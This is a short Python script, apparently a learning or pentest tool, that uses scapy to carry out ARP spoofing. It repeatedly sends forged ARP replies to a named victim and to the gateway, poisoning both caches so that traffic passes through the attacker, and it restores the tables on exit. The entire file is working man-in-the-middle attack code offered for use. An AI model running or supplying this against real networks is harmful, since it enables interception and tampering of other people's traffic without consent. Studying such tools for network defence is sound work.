from difflib import restore
from tabnanny import verbose
import scapy.all as scapy
import time
import argparse

def get_args():
    parser=argparse.ArgumentParser(description="ARP Spoofer's Victim and Gateway Address")
    parser.add_argument("-t","--target",help="Enter the victim's ip",required=True)
    parser.add_argument("-g","--gateway",help="Enter gateway's ip")
    args=parser.parse_args()
    return args

def get_mac(ip):
    arp_request=scapy.ARP(pdst=ip)
    broadcast=scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_req_brd=broadcast/arp_request
    ans=scapy.srp(arp_req_brd,timeout=1,verbose=False)[0]
    return ans[0][1].hwsrc

def spoof(target_ip,spoof_ip):
    target_mac=get_mac(target_ip)
    arp_response_spoofed=scapy.ARP(op=2,pdst=target_ip,hwdst=target_mac,psrc=spoof_ip)
    scapy.send(arp_response_spoofed,verbose=False)


def reset(dst_ip,src_ip):
    src_mac=get_mac(src_ip)
    dst_mac=get_mac(dst_ip)
    packet=scapy.ARP(op=2,pdst=dst_ip,hwdst=dst_mac,psrc=src_ip,hwsrc=src_mac)
    #in this packet we had to specify the source mac , as we are restting table to original 
    scapy.send(packet,count=4,verbose=False)


if __name__ == '__main__':
    sent_pack_count=0  
    args=get_args()
    # need to add code here if gateway was not specified then use default using route-n command
    try:  
        while True:
            spoof(args.target,args.gateway) #spoofs victim that we are at gatways's ip
            spoof(args.gateway,args.target) #spoofs router that we are at victim's ip
            sent_pack_count+=2
            print("\r[+] Packets sent : "+str(sent_pack_count),end="")
            time.sleep(4)
    except KeyboardInterrupt:
        print("\n[*] Quitting---------")
        reset(args.target,args.gateway)
        reset(args.gateway,args.target)
